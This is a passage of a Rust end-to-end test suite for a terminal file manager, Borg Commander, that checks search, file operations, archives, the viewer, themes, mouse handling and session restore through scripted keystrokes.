    app.send(keys::alt(KeyCode::Char('w')))?;
    app.send(keys::enter())?;
    let found = app.wait_until("the files with the text", |s| {
        s.contains("Search: * containing \"release\"") && s.contains("finished")
    })?;
    ensure!(
        found.contains("1/1 items") && found.contains("plan.md:3") && found.contains("1 binary or too large"),
        "only the text file is listed, on its first match\n{}",
        found.text()
    );
    app.send(keys::f(3))?;
    app.wait_until("the source on the match with the find bar ready", |s| {
        s.contains("# Plan") && s.contains("1 of 2")
    })?;
    app.send(keys::enter())?;
    app.wait_text("2 of 2")?;
    Ok(())
}

#[test]
fn patterns_left_out_of_searches_are_edited_from_the_search_dialog_and_saved() -> Result<()> {
    let fixture = fixture()?;
    fixture.file("alpha/one.bak", "old\n")?;
    let mut app = start(&fixture, "search-exclusions")?;
    app.send(keys::ctrl('f'))?;
    app.wait_text("F4 Edit")?;
    app.send(keys::f(4))?;
    app.wait_text("+ Add a pattern")?;
    app.send(keys::key(KeyCode::Insert))?;
    app.send("*.bak")?;
    app.send(keys::enter())?;
    app.wait_until("the pattern saved", |_| {
        fs::read_to_string(fixture.config_file()).is_ok_and(|saved| saved.contains("exclude = [\"*.bak\"]"))
    })?;
    app.send(keys::esc())?;
    app.wait_text("Name or glob")?;
    app.send(keys::ctrl('u'))?;
    app.send("one*")?;
    app.send(keys::enter())?;
    let found = app.wait_until("the search done", |s| s.contains("Search: one*") && s.contains("finished"))?;
    ensure!(found.contains("one.txt") && !found.contains("one.bak"), "the pattern applies\n{}", found.text());
    Ok(())
}

#[test]
fn theme_picker_escape_reverts_preview() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "theme-escape")?;
    let config = fs::read_to_string(fixture.config_file())?;
    let original = app.settle()?.style_of("notes.txt");

    open_theme_picker(&mut app)?;
    app.send(keys::down())?.send(keys::down())?;
    app.wait_until("preview changed", |s| s.style_of("notes.txt") != original)?;
    app.send(keys::esc())?;
    app.wait_until("original theme back", |s| !s.contains("Enter keep") && s.style_of("notes.txt") == original)?;
    ensure!(fs::read_to_string(fixture.config_file())? == config, "escape must not save");
    Ok(())
}

#[test]
fn large_directories_list_fully_and_jump_to_end() -> Result<()> {
    const COUNT: usize = 20_000;
    let fixture = fixture()?;
    let big = fixture.many("big", COUNT)?;
    let mut app = Session::builder(BORG, &fixture).cwd(&big).label("large").spawn()?;

    let footer = format!("{COUNT} items");
    app.wait_until("left panel fully listed", |s| left_panel(s).contains(&footer))?;
    app.send(keys::key(KeyCode::End))?;
    app.wait_until("last entry highlighted", |s| highlighted(s, "item_019999.dat"))?;
    app.checkpoint("end-of-large-dir")?;
    Ok(())
}

#[test]
fn resize_reflows_layout() -> Result<()> {
    const COLS: u16 = 64;
    const ROWS: u16 = 18;
    let fixture = fixture()?;
    let mut app = start(&fixture, "resize")?;

    app.resize(COLS, ROWS)?;
    app.wait_until("layout at new size", |s| {
        let lines = s.lines();
        let top_fits = lines
            .first()
            .is_some_and(|top| top.chars().count() == usize::from(COLS) && top.ends_with(TOP_RIGHT_CORNERS));
        top_fits && lines[usize::from(ROWS - 2)].starts_with(FIRST_KEY)
    })?;
    app.checkpoint("resized")?;
    Ok(())
}

#[test]
fn hidden_2048_modal_plays_undoes_resizes_and_restores_after_restart() -> Result<()> {
    use borg_core::SavedGame2048;
    let fixture = fixture()?;
    let path = fixture.state().join("2048.json");
    fs::create_dir_all(fixture.state())?;
    let initial = SavedGame2048 {
        version: 1,
        cells: [1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0],
        score: 0,
        best: 0,
        random: 42,
        continued: false,
    };
    fs::write(&path, serde_json::to_vec(&initial)?)?;
    let load = || fs::read(&path).ok().and_then(|bytes| serde_json::from_slice::<SavedGame2048>(&bytes).ok());
    let mut app = start(&fixture, "2048")?;
    app.send(keys::f(1))?;
    app.wait_text(&format!("version {}", env!("CARGO_PKG_VERSION")))?;
    app.send("2048")?;
    app.wait_text("Score 0    Best 0")?;
    app.wait_text("U Undo")?;
    app.send(keys::left())?;
    app.wait_text("Score 4    Best 4")?;
    app.send("u")?;
    app.wait_text("Score 0    Best 4")?;
    ensure!(load().is_some_and(|saved| saved.cells == initial.cells && saved.random == initial.random));
    app.send(keys::left())?;
    app.wait_text("Score 4    Best 4")?;
    app.send("r")?;
    app.wait_text("Score 0    Best 4")?;
    let restarted = load().unwrap();
    ensure!(restarted.cells.iter().filter(|&&cell| cell > 0).count() == 2);
    app.resize(1, 1)?;
    app.resize(64, 18)?;
    app.wait_text("Score 0    Best 4")?;
    ensure!(load() == Some(restarted.clone()));
    app.checkpoint("2048-modal")?;
    app.send(keys::esc())?;
    app.wait_gone("Join matching tiles")?;
    app.send(keys::f(1))?;
    app.wait_text(&format!("version {}", env!("CARGO_PKG_VERSION")))?;
    app.send("2048")?;
    app.wait_text("Score 0    Best 4")?;
    ensure!(load() == Some(restarted.clone()));
    app.send(keys::esc())?;
    app.wait_gone("Join matching tiles")?;
    app.send(keys::f(10))?;
    app.wait_text("Quit Borg Commander?")?;
    app.send("y")?;
    app.wait_exit()?;
    drop(app);
    let mut again = start(&fixture, "2048-restored")?;
    again.send(keys::f(1))?;
    again.wait_text(&format!("version {}", env!("CARGO_PKG_VERSION")))?;
    again.send("2048")?;
    again.wait_text("Score 0    Best 4")?;
    ensure!(load() == Some(restarted));
    Ok(())
}

#[test]
fn f10_quits_cleanly() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "quit")?;
    app.send(keys::f(10))?;
    app.wait_text("Quit Borg Commander?")?;
    app.send("y")?;
    ensure!(app.wait_exit()?.success(), "non-zero exit");
    Ok(())
}

#[test]
fn borg_refuses_to_start_inside_itself() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "nested")?;

    app.send(format!("'{BORG}'; echo nested-exit=$?"))?.send(keys::enter())?;
    app.wait_until("refusal with explanation", |s| {
        s.contains("nested-exit=1") && s.contains("borg is already running")
    })?;
    app.send(keys::ctrl('o'))?;
    app.wait_text(READY)?;
    Ok(())
}

#[test]
fn every_installed_shell_integrates() -> Result<()> {
    let shells = Shell::available();
    ensure!(!shells.is_empty(), "no supported shell installed");

    for (shell, _) in shells {
        let fixture = fixture()?;
        let label = format!("shell-{}", shell.program());
        let mut app = start_with(&fixture, &label, shell)?;

        app.send("echo integration-ok")?.send(keys::enter())?;
        app.wait_text("integration-ok")?;

        app.send("cd alpha")?.send(keys::enter())?;
        app.send(keys::ctrl('o'))?;
        app.wait_until(&format!("{} reported cwd", shell.program()), |s| s.contains("one.txt"))?;

        app.send(keys::down())?.send(keys::enter())?;
        app.wait_until(&format!("{} prompt detected as empty", shell.program()), |s| s.contains("0 items"))?;
    }
    Ok(())
}

#[test]
fn marks_files_with_keys_and_patterns() -> Result<()> {
    let fixture = fixture()?;
    fixture.file("b.rs", "")?;
    fixture.file("c.rs", "")?;
    fixture.freeze()?;
    let mut app = Session::builder(BORG, &fixture).label("marks").spawn()?;
    app.wait_text("6 items")?;

    app.send(keys::down())?.send(keys::key(KeyCode::Insert))?;
    app.wait_text(&marked_footer(1))?;
    app.send(keys::with(KeyCode::Down, crossterm::event::KeyModifiers::SHIFT))?;
    app.wait_text(&marked_footer(2))?;

    app.send("*")?;
    app.wait_text(&marked_footer(4))?;
    app.send("-")?.send(keys::enter())?;
    app.wait_gone("marked")?;

    app.send("+")?;
    app.wait_text("Files matching")?;
    app.send(keys::ctrl('u'))?.send("*.RS")?.send(keys::enter())?;
    let screen = app.wait_text(&marked_footer(2))?;
    ensure!(screen.contains("2 marked · 2 files"), "status line should summarise\n{}", screen.text());
    app.checkpoint("marked")?;
    Ok(())
}

#[test]
fn file_operations_run_through_the_shell() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "file-ops")?;
    let work = fixture.work();

    app.send(keys::f(7))?;
    app.wait_text("Make directory")?;
    app.send("made")?.send(keys::enter())?;
    app.wait_until("new folder focused", |s| highlighted(s, "/ made") && panels_ready(s))?;
    ensure!(work.join("made").is_dir());

    app.send(keys::tab())?.send(keys::down())?.send(keys::down())?.send(keys::enter())?;
    app.wait_until("right panel inside beta", |s| s.contains("/beta ") || s.lines()[0].contains("beta"))?;
    app.send(keys::tab())?;

    app.send(keys::key(KeyCode::End))?;
    app.send(keys::up())?;
    app.wait_until("cursor on notes", |s| highlighted(s, " notes.txt"))?;
    app.send(keys::f(5))?;
    app.wait_until("destination defaults to other panel", |s| {
        s.contains("Copy \"notes.txt\" to") && s.contains("/work/beta")
    })?;
    app.checkpoint("copy-dialog")?;
    let screen = app.wait_text("[ ] Optimize copying for hard drives")?;
    let (x, y) = screen.find("[ ] Optimize copying for hard drives").unwrap();
    app.send(mouse(0, x, y))?;
    app.wait_text("[x] Optimize copying for hard drives")?;
    app.send(keys::tab())?;
    app.send(keys::tab())?.send(" ")?;
    app.wait_text("[ ] Optimize copying for hard drives")?;
    app.send(" ")?;
    app.wait_text("[x] Optimize copying for hard drives")?;
    app.send(keys::enter())?;
    app.wait_until("copy finished", |s| work.join("beta/notes.txt").is_file() && panels_ready(s))?;

    app.send(keys::f(6))?;
    app.wait_text("Move \"notes.txt\" to")?;
    app.send(keys::ctrl('u'))?.send("made")?.send(keys::enter())?;
    app.wait_until("move finished", |s| {
        work.join("made/notes.txt").is_file() && !left_panel(s).contains("notes.txt") && panels_ready(s)
    })?;
    ensure!(highlighted(&app.settle()?, "* run.sh"), "cursor should move to the next file after a move");

    app.send(keys::key(KeyCode::Home))?.send(keys::down())?;
    app.wait_until("cursor on alpha", |s| highlighted(s, "/ alpha"))?;
    app.send(keys::f(8))?;
    app.wait_text("Delete \"alpha\" permanently?")?;
    app.checkpoint("delete-confirm")?;
    app.send(keys::enter())?;
    app.wait_gone("Delete \"alpha\" permanently?")?;
    ensure!(work.join("alpha").exists(), "No is selected first and keeps the folder");
    app.send(keys::f(8))?;
    app.wait_text("Delete \"alpha\" permanently?")?;
    app.send("y")?;
    app.wait_until("alpha deleted", |_| !work.join("alpha").exists())?;
    app.wait_gone("/ alpha")?;
    Ok(())
}

#[test]
fn compresses_selection_and_extracts_archives() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "archives")?;
    let work = fixture.work();

    app.send(keys::down())?;
    app.wait_until("cursor on alpha", |s| highlighted(s, "/ alpha"))?;
    choose(&mut app, FILE_MENU, "Compress…")?;
    app.wait_text("alpha.tar.gz")?;
    app.send(keys::enter())?;
    app.wait_until("archive created", |s| {
        work.join("alpha.tar.gz").is_file()
            && left_panel(s).contains("5 items")
            && highlighted(s, "alpha.tar.gz")
            && panels_ready(s)
            && prompt(s).trim() == "$"
    })?;

    app.send(keys::tab())?.send(keys::down())?.send(keys::down())?.send(keys::enter())?;
    app.wait_until("right panel inside beta", |s| s.lines()[0].contains("beta"))?;
    app.send(keys::tab())?;
    choose(&mut app, FILE_MENU, "Extract to other panel")?;
    app.wait_until("extracted into beta", |_| work.join("beta/alpha/one.txt").is_file())?;
    Ok(())
}

/// Makes `archive` in the fixture's folder from `files` there with the system's tar, as
/// Compress does.
fn system_tar(fixture: &Fixture, flags: &str, archive: &str, files: &[&str]) -> Result<PathBuf> {
    let status = std::process::Command::new("tar")
        .env("COPYFILE_DISABLE", "1")
        .current_dir(fixture.work())
        .arg(flags)
        .arg(archive)
        .args(files)
        .status()?;
    ensure!(status.success(), "tar could not make {archive}");
    Ok(fixture.work().join(archive))
}

/// The sizes of the entries named `name` that Borg lists in `archive`, or `None` while it does
/// not list.
fn stored_sizes(archive: &Path, name: &str) -> Option<Vec<u64>> {
    let archive = borg_archive::Archive { path: archive, password: None, tool: None };
    let index = archive.index(&mut |_, _| true).ok()?;
    Some(index.list("")?.filter(|item| item.name() == name).map(|item| item.size).collect())
}

/// Opens `archive` in the right panel and comes back to the left one once the panel shows the
/// archive's files. Until Borg has read the archive, the panel keeps the badge over the folder
/// it came from, which may hold files of the same names.
fn open_on_the_right(app: &mut Session, archive: &str, holds: &str) -> Result<()> {
    let inside = format!("{CRUMB_SEPARATOR}{archive}");
    app.send(keys::tab())?.send(keys::ctrl('s'))?.send(archive)?.send(keys::enter())?;
    app.wait_until("cursor on the archive", |s| status(s).ends_with(archive))?;
    app.send(keys::enter())?;
    app.wait_until("the archive's files", |s| {
        let panel = right_panel(s);
        panel.lines().next().is_some_and(|title| title.contains(&inside)) && panel.contains(holds)
    })?;
    app.send(keys::tab())?;
    Ok(())
}

#[test]
fn a_file_that_grows_while_a_copy_into_a_tar_waits_goes_in_whole() -> Result<()> {
    const GROWTH: usize = 700;
    const ALPHA: &str = "alpha\n";
    let fixture = fixture()?;
    fixture.file("a.txt", ALPHA)?;
    let archive = system_tar(&fixture, "-czf", "backup.tar.gz", &["a.txt"])?;
    let log = fixture.file("log.txt", "first line\n")?;
    crawling_drives(&fixture)?;
    let mut app = start_like(&fixture, "tar-grows", 7)?;
    open_on_the_right(&mut app, "backup.tar.gz", "a.txt")?;
    app.send(keys::ctrl('s'))?.send("log")?.send(keys::enter())?;
    app.wait_until("cursor on the log", |s| status(s).ends_with("log.txt"))?;
    app.send(keys::f(5))?;
    app.wait_text("Copy \"log.txt\" to")?;
    app.send(keys::enter())?;
    app.wait_text("Long job")?;
    fs::OpenOptions::new().append(true).open(&log)?.write_all("x".repeat(GROWTH).as_bytes())?;
    let grown = fs::metadata(&log)?.len();
    app.send("s")?;
    let stored = app.wait_until("the log in the archive", |_| {
        stored_sizes(&archive, "log.txt").is_some_and(|sizes| !sizes.is_empty())
    });
    ensure!(stored.is_ok(), "the archive never listed log.txt: {:?}", stored_sizes(&archive, "log.txt"));
    ensure!(stored_sizes(&archive, "log.txt") == Some(vec![grown]), "{:?}", stored_sizes(&archive, "log.txt"));
    ensure!(stored_sizes(&archive, "a.txt") == Some(vec![ALPHA.len() as u64]), "the archive lost a.txt");
    Ok(())
}

#[test]
fn moving_two_files_of_one_name_into_a_tar_asks_and_keeps_the_one_left_out() -> Result<()> {
    let fixture = fixture()?;
    let work = fixture.work();
    fixture.file("beta/one.txt", "BETA source\n")?;
    fixture.file("readme.txt", "evidence\n")?;
    let archive = system_tar(&fixture, "-cf", "evidence.tar", &["readme.txt"])?;
    let mut app = start_like(&fixture, "move-one-name", 6)?;
    open_on_the_right(&mut app, "evidence.tar", "readme.txt")?;
    app.send(keys::ctrl('f'))?;
    app.wait_text("Name or glob")?;
    app.send(keys::ctrl('u'))?.send("one.txt")?.send(keys::enter())?;
    app.wait_until("both matches", |s| {
        s.contains("Search: one.txt") && s.contains("2/2 items") && s.contains("finished")
    })?;
    app.send(keys::key(KeyCode::Home))?.send(keys::ctrl('t'))?.send(keys::ctrl('t'))?;
    app.wait_text("2 marked")?;
    app.send(keys::f(6))?;
    app.wait_text("Move")?;
    app.send(keys::enter())?;
    app.wait_text("Already exists")?;
    app.send("s")?;
    let originals = [work.join("alpha/one.txt"), work.join("beta/one.txt")];
    app.wait_until("one original moved in", |_| originals.iter().filter(|original| original.exists()).count() == 1)?;
    let kept = originals.iter().find(|original| original.exists()).context("one original stays")?;
    let moved = if *kept == originals[0] { "BETA source\n" } else { "1\n" };
    ensure!(
        stored_sizes(&archive, "one.txt") == Some(vec![moved.len() as u64]),
        "{:?}",
        stored_sizes(&archive, "one.txt")
    );
    ensure!(fs::read_to_string(kept)? != moved, "the original left out holds the other file");
    Ok(())
}

#[test]
fn dot_dot_leaves_a_folder_of_an_archive_that_went_away() -> Result<()> {
    let fixture = fixture()?;
    site_zip(&fixture)?;
    let mut app = start_like(&fixture, "archive-gone", 5)?;
    app.send(keys::key(KeyCode::End))?;
    app.wait_until("cursor on the archive", |s| highlighted(s, " site.zip"))?;
    app.send(keys::enter())?;
    app.wait_until("the archive's files", |s| s.contains("▤ zip") && s.contains("/ docs"))?;
    app.send(keys::key(KeyCode::End))?.send(keys::up())?;
    app.wait_until("cursor on docs", |s| highlighted(s, "/ docs"))?;
    app.send(keys::enter())?;
    app.wait_until("inside docs", |s| left_panel(s).contains("guide.md"))?;
    fs::remove_file(fixture.work().join("site.zip"))?;
    app.send(keys::left())?;
    app.wait_until("back in the folder that held the archive", |s| {
        !s.contains("▤ zip") && left_panel(s).contains("notes.txt")
    })?;
    app.send(keys::key(KeyCode::Home))?.send(keys::down())?.send(keys::enter())?;
    app.wait_until("panel still moves", |s| left_panel(s).contains("one.txt"))?;
    Ok(())
}

#[test]
fn viewer_shows_files_wraps_and_handles_huge_files() -> Result<()> {
    const HUGE: u64 = 2 << 30;
    let fixture = fixture()?;
    let long_line = format!("{}END\n", "x".repeat(150));
    fixture.file("long.txt", &format!("first\n{long_line}last\n"))?;
    let huge = fixture.file("huge.log", "start of huge\n")?;
    let file = std::fs::OpenOptions::new().write(true).open(&huge)?;
    file.set_len(HUGE)?;
    std::os::unix::fs::FileExt::write_all_at(&file, b"\nthe very end\n", HUGE - 14)?;
    drop(file);
    let mut app = start_like(&fixture, "viewer", 6)?;

    app.send(keys::key(KeyCode::End))?;
    app.send(keys::up())?.send(keys::up())?;
    app.wait_until("cursor on long.txt", |s| highlighted(s, " long.txt"))?;
    app.send(keys::f(3))?;
    app.wait_until("wrapped view", |s| s.contains("first") && s.contains("END") && s.contains("· wrap"))?;
    app.checkpoint("wrapped")?;

    app.send("w")?;
    app.wait_until("unwrapped hides tail", |s| s.contains("nowrap") && !s.contains("END"))?;
    app.send(keys::esc())?;
    app.wait_text("6 items")?;

    app.send(keys::up())?;
    app.wait_until("cursor on huge.log", |s| highlighted(s, " huge.log"))?;
    app.send(keys::enter())?;
    app.wait_text("start of huge")?;
    app.send(keys::key(KeyCode::End))?;
    app.wait_until("end of huge file", |s| s.contains("the very end") && s.contains("100%"))?;
    app.checkpoint("huge-file-end")?;
    Ok(())
}

fn start_like(fixture: &Fixture, label: &str, items: usize) -> Result<Session> {
    let mut session = Session::builder(BORG, fixture).label(label).spawn()?;
    session.wait_text(&format!("{items} items"))?;
    session.wait_until("shell prompt", |s| prompt(s).starts_with('$'))?;
    Ok(session)
}

/// Two Borgs open at once each answer the Long job question for a file in an archive. The
/// answer the first gave about the archive survives the second one's answer about the kind of
/// drive, and `drives.json` stays its owner's alone.
#[test]
fn two_borgs_keep_each_others_long_job_answers() -> Result<()> {
    use std::os::unix::fs::PermissionsExt;
    const PERMISSIONS: u32 = 0o777;
    const OWNER_ONLY: u32 = 0o600;
    let fixture = fixture()?;
    site_zip(&fixture)?;
    crawling_drives(&fixture)?;
    let mut first = start_like(&fixture, "drives-first", 5)?;
    let made = std::process::Command::new(BORG)
        .args(["sessions", "create", "Second"])
        .env("BORG_STATE_DIR", fixture.state())
        .output()?;
    ensure!(made.status.success(), "{}", String::from_utf8_lossy(&made.stderr));
    let mut second = Session::builder(BORG, &fixture).args(&["--session", "Second"]).label("drives-second").spawn()?;
    second.wait_text("5 items")?;
    for (borg, always) in [(&mut first, "f"), (&mut second, "d")] {
        borg.send(keys::key(KeyCode::End))?;
        borg.wait_until("cursor on the archive", |s| highlighted(s, " site.zip"))?;
        borg.send(keys::enter())?;
        borg.wait_until("the archive's files", |s| s.contains("▤ zip") && s.contains("readme.md"))?;
        borg.send(keys::key(KeyCode::End))?;
        borg.wait_until("cursor on readme", |s| highlighted(s, " readme.md"))?;
        borg.send(keys::f(4))?.wait_text("Long job")?;
        borg.send(always)?.wait_text("read me from the zip")?;
    }
    let file = fixture.state().join("drives.json");
    let known: serde_json::Value = serde_json::from_slice(&fs::read(&file)?)?;
    let quiet = &known["quiet"];
    let archive = quiet["files"].as_array().into_iter().flatten().filter_map(serde_json::Value::as_str);
    ensure!(archive.into_iter().any(|path| path.ends_with("/site.zip")), "the first Borg's answer stays: {known}");
    ensure!(quiet["kinds"].as_array().is_some_and(|kinds| !kinds.is_empty()), "beside the second's: {known}");
    ensure!(fs::metadata(&file)?.permissions().mode() & PERMISSIONS == OWNER_ONLY, "owner-only");
    Ok(())
}

#[test]
fn status_line_shows_details_and_can_be_hidden() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "status-line")?;

    app.send(keys::key(KeyCode::End))?;
    app.wait_text("-rwxr-xr-x")?;
    app.checkpoint("status-line")?;

    toggle_setting(&mut app, "Status line")?;
    app.wait_gone("-rwxr-xr-x")?;
    let saved = fs::read_to_string(fixture.config_file())?;
    ensure!(saved.contains("status-line = false"), "config was {saved:?}");
    Ok(())
}

#[test]
fn brief_listing_and_menu_bar() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "brief")?;

    app.send(keys::f(9))?;
    let menu = app.wait_until("left menu unfolded", |s| {
        s.contains(MENU_TITLES) && s.contains("Full listing") && s.contains("Sort by size")
    })?;
    ensure!(menu.contains("Brief listing"), "left menu\n{}", menu.text());
    app.checkpoint("menu-open")?;
    app.send(keys::esc())?;
    app.wait_gone(MENU_TITLES)?;

    choose(&mut app, LEFT_MENU, "Brief listing")?;
    app.wait_until("brief listing without dates", |s| {
        let left = left_panel(s);
        left.contains("/ alpha") && !left.contains("2021")
    })?;
    app.checkpoint("brief")?;
    Ok(())
}

#[test]
fn panels_resize_with_alt_shift_arrows() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "split")?;
    let corner = |s: &Snapshot| s.lines()[0].chars().position(|c| TOP_RIGHT_CORNERS.contains(&c));
    let before = corner(&app.settle()?);

    const PRESSES: usize = 5;
    const COLUMNS_PER_PRESS: usize = 2;
    let widen = keys::with(KeyCode::Right, crossterm::event::KeyModifiers::ALT | crossterm::event::KeyModifiers::SHIFT);
    (0..PRESSES).try_for_each(|_| app.send(&widen).map(drop))?;
    let target = before.map(|b| b + PRESSES * COLUMNS_PER_PRESS);
    app.wait_until("left panel ten columns wider", |s| corner(s) == target)?;
    app.checkpoint("wide-left")?;
    Ok(())
}

#[test]
fn session_and_shell_output_are_restored() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "session")?;

    app.send(keys::tab())?.send(keys::down())?.send(keys::enter())?;
    app.wait_until("right panel inside alpha", |s| s.contains("one.txt"))?;
    app.send(keys::tab())?;
    toggle_setting(&mut app, "Restore shell output on start")?;
    app.send("echo remembered-$((6*7))")?.send(keys::enter())?;
    app.wait_text("remembered-42")?;
    app.send(keys::ctrl('o'))?;
    app.wait_text(READY)?;
    app.send(keys::f(10))?;
    app.wait_text("Quit Borg Commander?")?;
    app.send("y")?;
    app.wait_exit()?;
    drop(app);

    let mut again = start(&fixture, "session-restored")?;
    let panels = again.settle()?;
    ensure!(panels.contains("one.txt"), "right panel should reopen alpha\n{}", panels.text());
    again.send(keys::ctrl('o'))?;
    again.wait_until("restored output with marker", |s| {
        s.contains("remembered-42") && s.contains("restored from the previous session")
    })?;
    again.checkpoint("restored-shell")?;
    Ok(())
}

#[test]
fn modern_theme_uses_rounded_corners() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("theme = \"aurora\"\n")?;
    let mut app = start(&fixture, "aurora")?;
    let screen = app.checkpoint("aurora")?;
    ensure!(screen.lines()[0].starts_with('╭'), "expected rounded corner\n{}", screen.text());
    Ok(())
}

#[test]
fn retired_animation_option_opens_panels_immediately() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("startup-animation = true\n")?;
    let mut app = Session::builder(BORG, &fixture).label("startup-direct").spawn()?;
    let panels = app.wait_text(READY)?;
    ensure!(!panels.contains(SPLASH_SUBTITLE), "startup must show panels");
    Ok(())
}

#[test]
fn about_screen_unlocks_the_cube_theme() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "about")?;
    app.send(keys::f(1))?;
    app.wait_text("Resistance is futile.")?;
    app.send(UNLOCK)?;
    app.wait_text("Cube theme unlocked")?;
    app.send(keys::esc())?;
    app.wait_gone("Resistance is futile.")?;

    let saved = fs::read_to_string(fixture.config_file())?;
    ensure!(saved.contains("unlocked = [\"cube\"]"), "config was {saved:?}");
    open_theme_picker(&mut app)?;
    app.wait_text("Cube")?;
    Ok(())
}

#[test]
fn screensaver_starts_when_idle_and_a_key_wakes_it() -> Result<()> {
    let fixture = fixture()?;
    fixture.configure("screensaver = true\nscreensaver-after = 1\n")?;
    let mut app = start(&fixture, "screensaver")?;
    app.wait_gone(READY)?;
    app.send(keys::down())?;
    let panels = app.wait_text(READY)?;
    ensure!(highlighted(&panels, ".."), "the waking key must not move the cursor\n{}", panels.text());
    Ok(())
}

#[test]
fn marking_seven_of_nine() -> Result<()> {
    let fixture = Fixture::new()?;
    CREW.iter().try_for_each(|name| fixture.file(name, "drone\n").map(drop))?;
    let mut app = Session::builder(BORG, &fixture).label("seven-of-nine").spawn()?;
    app.wait_text("9 items")?;
    app.send(keys::down())?;
    (0..SEVEN).try_for_each(|_| app.send(keys::key(KeyCode::Insert)).map(drop))?;
    app.wait_text("Seven of Nine")?;
    app.send(keys::key(KeyCode::Insert))?.send(keys::key(KeyCode::Insert))?;
    app.wait_text("all 9 assimilated")?;
    app.checkpoint("assimilated")?;
    Ok(())
}

#[test]
fn f3_on_a_picture_shows_it_and_steps_to_the_next() -> Result<()> {
    let fixture = Fixture::new()?;
    for (name, shade) in [("a.png", 40u8), ("b.png", 200u8)] {
        let rgba = (0..32 * 16).flat_map(|_| [shade, 90, 255 - shade, 255]).collect();
        let picture = borg_gfx::Picture::from_rgba(32, 16, rgba)?;
        fs::write(fixture.work().join(name), picture.png()?)?;
    }
    let mut app = Session::builder(BORG, &fixture).label("picture").spawn()?;
    app.wait_text("2 items")?;
    app.send(keys::down())?.send(keys::f(3))?;
    let first = app.wait_text("32×16 · PNG")?;
    ensure!(first.contains("▀") && first.contains("a.png"), "picture not drawn\n{}", first.text());
    app.send(keys::right())?;
    app.wait_until("second picture", |s| s.contains("b.png · 32×16"))?;
    app.send(keys::esc())?;
    let panels = app.wait_text("2 items")?;
    ensure!(highlighted(&panels, "b.png"), "panel cursor should follow the viewer\n{}", panels.text());
    Ok(())
}

#[test]
fn ctrl_s_finds_files_as_you_type() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "find")?;
    app.send(keys::ctrl('s'))?;
    app.wait_text(" Find ")?;
    app.send("note")?;
    app.wait_until("cursor on notes", |s| highlighted(s, "notes.txt") && s.contains("1/1"))?;
    app.send(keys::enter())?;
    app.wait_gone(" Find ")?;
    app.send(keys::f(3))?;
    app.wait_text("hello")?;
    Ok(())
}

#[test]
fn quick_view_and_info_replace_the_other_panel() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "aside")?;
    app.send(keys::ctrl('s'))?.send("note")?.send(keys::enter())?;
    app.wait_until("cursor on notes", |s| status(s).ends_with("notes.txt"))?;
    app.send(keys::ctrl('q'))?;
    app.wait_until("quick view of notes", |s| s.contains("Quick view · notes.txt") && s.contains("hello"))?;
    app.send(keys::ctrl('l'))?;
    app.wait_until("info about notes", |s| s.contains("Info · notes.txt") && s.contains("6 bytes"))?;
    app.send(keys::ctrl('l'))?;
    app.wait_gone("Info · notes.txt")?;
    Ok(())
}

#[test]
fn copying_onto_an_existing_file_asks_and_can_keep_both() -> Result<()> {
    let fixture = fixture()?;
    fixture.file("beta/notes.txt", "older\n")?;
    let mut app = start(&fixture, "conflict")?;
    app.send(keys::tab())?.send(keys::down())?.send(keys::down())?.send(keys::enter())?;
    app.wait_until("right panel inside beta", |s| s.lines()[0].contains("beta") && s.contains("1 item"))?;
    app.send(keys::tab())?;
    app.send(keys::key(KeyCode::End))?.send(keys::up())?;
    app.wait_until("cursor on notes", |s| status(s).ends_with("notes.txt"))?;
    app.send(keys::f(5))?;
    app.wait_until("destination prompt", |s| s.contains("Copy \"notes.txt\" to") && s.contains("/work/beta"))?;
    app.send(keys::enter())?;
    app.wait_text("Already exists")?;
    app.send("k")?;
    app.wait_until("copied with a new name", |_| fixture.work().join("beta/notes (2).txt").is_file())?;
    app.wait_text("Copied 1 file")?;
    ensure!(fs::read_to_string(fixture.work().join("beta/notes.txt"))? == "older\n", "the existing file must stay");
    ensure!(fs::read_to_string(fixture.work().join("beta/notes (2).txt"))? == "hello\n", "the copy keeps its content");
    Ok(())
}

fn mouse(kind: u8, x: u16, y: u16) -> String {
    format!("\x1b[<{kind};{};{}M", x + 1, y + 1)
}

#[test]
fn wheel_momentum_after_leaving_the_console_does_not_move_the_panel() -> Result<()> {
    const WHEEL_UP: u8 = 64;
    const WHEEL_DOWN: u8 = 65;
    let fixture = fixture()?;
    let mut app = start(&fixture, "wheel-momentum")?;
    app.send("printf 'line-%03d\\n' {1..60}")?.send(keys::enter())?;
    app.wait_text("line-060")?;
    app.wait_text("Borg console")?;
    let burst = |direction| (0..6).map(|_| mouse(direction, 10, 5)).collect::<String>();
    app.send(burst(WHEEL_UP))?.send(keys::ctrl('o'))?.send(burst(WHEEL_DOWN))?;
    app.wait_until("panels back", panels_ready)?;
    app.pump(std::time::Duration::from_millis(300))?;
    let after = app.settle()?;
    ensure!(
        status(&after).contains("parent directory"),
        "the console's wheel burst moved the panel: {}",
        status(&after)
    );
    app.pump(std::time::Duration::from_millis(400))?;
    app.send(mouse(WHEEL_DOWN, 10, 5))?;
    app.wait_until("a new wheel gesture moves the panel", |s| !status(s).contains("parent directory"))?;
    Ok(())
}

#[test]
fn mouse_opens_menus_and_activates_items() -> Result<()> {
    let fixture = fixture()?;
    let mut app = start(&fixture, "mouse-menus")?;
    let screen = app.settle()?;
    let (x, y) = screen.find("9Menu").ok_or_else(|| anyhow::anyhow!("menu action missing"))?;
    app.send(mouse(0, x, y))?;
    let screen = app.wait_text(MENU_TITLES)?;
    let (x, y) = screen.find("Options").ok_or_else(|| anyhow::anyhow!("Options missing"))?;
    app.send(mouse(0, x, y))?;
    let screen = app.wait_text("Theme…")?;
